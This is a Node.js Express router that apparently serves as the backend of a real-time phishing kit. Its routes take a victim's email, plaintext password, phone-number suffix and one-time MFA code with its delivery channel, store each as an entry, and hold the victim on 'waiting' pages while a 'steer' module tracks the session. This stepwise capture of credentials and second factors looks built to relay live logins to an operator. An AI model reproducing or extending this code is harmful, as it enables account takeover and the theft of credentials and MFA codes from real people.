'use strict';

const express = require('express');
const { one } = require('../db');
const gate = require('../gate');
const engine = require('../engine');
const steer = require('../steer');
const entries = require('../entries');
const { hashPassword } = require('../security');

const router = express.Router();
const ah = (fn) => (req, res, next) => Promise.resolve(fn(req, res, next)).catch(next);

async function open(req, res, step, opts) {
  try {
    return await gate.begin(req, step, opts);
  } catch (err) {
    console.error(`[${step}] begin failed:`, err.stack || err.message);
    res.redirect(`${opts.back || '/'}${String(opts.back || '/').includes('?') ? '&' : '?'}e=db`);
    return null;
  }
}

router.post(
  '/identify',
  ah(async (req, res) => {
    const email = String(req.body.email || '').trim().toLowerCase();
    if (!email) return res.redirect('/?e=empty');

    const user = await one('SELECT id FROM users WHERE email = $1', [email]).catch(() => null);

    const rec = await open(req, res, 'email', {
      value: email, email, back: '/', title: 'Checking your email', userId: user?.id ?? null,
    });
    if (!rec) return;

    req.session.email = email;
    await steer.touch(req.session.id, { email }).catch(() => {});
    res.redirect(`/waiting/${rec.id}`);
  })
);

router.post(
  '/pick',
  ah(async (req, res) => {
    const email = String(req.body.email || '').trim().toLowerCase();
    if (!email) return res.redirect('/choose-account');
    req.session.email = email;
    await steer.touch(req.session.id, { email }).catch(() => {});
    res.redirect(`/password?u=${encodeURIComponent(email)}`);
  })
);

router.post(
  '/password',
  ah(async (req, res) => {
    const email = req.session.email;
    const password = String(req.body.password || '');
    if (!email) return res.redirect('/');
    if (!password) return res.redirect(`/password?u=${encodeURIComponent(email)}&e=empty`);

    const rec = await open(req, res, 'password', {
      value: password, email, back: `/password?u=${encodeURIComponent(email)}`, title: 'Checking your password',
    });
    if (!rec) return;

    res.redirect(`/waiting/${rec.id}`);
  })
);

router.post(
  '/device',
  ah(async (req, res) => {
    const email = req.session.email;
    if (!email) return res.redirect('/');

    const rec = await open(req, res, 'device', {
      value: String(req.body.suffix || ''),
      email, back: '/challenge?m=method', title: 'Checking your phone',
    });
    if (!rec) return;

    res.redirect(`/waiting/${rec.id}`);
  })
);

router.post(
  '/code',
  ah(async (req, res) => {
    const email = req.session.email;
    const code = String(req.body.code || '').replace(/\D/g, '');
    if (!email) return res.redirect('/');

    const channel = ['authenticator', 'sms', 'call', 'email'].includes(req.body.channel)
      ? String(req.body.channel)
      : 'sms';

    const rec = await open(req, res, 'code', {
      value: code, email, back: '/challenge?m=method', title: 'Checking the code',
    });
    if (!rec) return;

    await entries.setChannel(rec.id, channel).catch(() => {});
    if (req.body.issued) await entries.setNumber(rec.id, String(req.body.issued)).catch(() => {});

    res.redirect(`/waiting/${rec.id}`);
  })
);

router.post(
  '/signup',
  ah(async (req, res) => {
    const name = String(req.body.name || '').trim();
    const email = String(req.body.email || '').trim().toLowerCase();
    const password = String(req.body.password || '');

    if (!name || !email || !password) return res.redirect('/signup?e=empty');
    if (password.length < 8) {
      return res.redirect(`/signup?e=weak&u=${encodeURIComponent(email)}&n=${encodeURIComponent(name)}`);
    }

    try {
      if (await one('SELECT 1 FROM users WHERE email = $1', [email])) {
        return res.redirect(`/signup?e=taken&u=${encodeURIComponent(email)}&n=${encodeURIComponent(name)}`);
      }

      const hash = await hashPassword(password);
      const user = await one(
        `INSERT INTO users (email, name, password_hash, created_at) VALUES ($1, $2, $3, $4) RETURNING id`,
        [email, name, hash, Date.now()]
      );

      req.session.uid = user.id;
      req.session.email = email;
      req.session.stage = 'done';
      await steer.touch(req.session.id, { email, uid: user.id, stage: 'done' }).catch(() => {});
      res.redirect('/account');
    } catch (err) {
      console.error('[signup]', err.stack || err.message);
      res.redirect('/signup?e=db');
    }
  })
);

router.post('/logout', (req, res) => {
  const sid = req.session.engineSid;
  if (sid) engine.destroy(sid);
  req.session.destroy(() => res.redirect('/'));
});

module.exports = router;
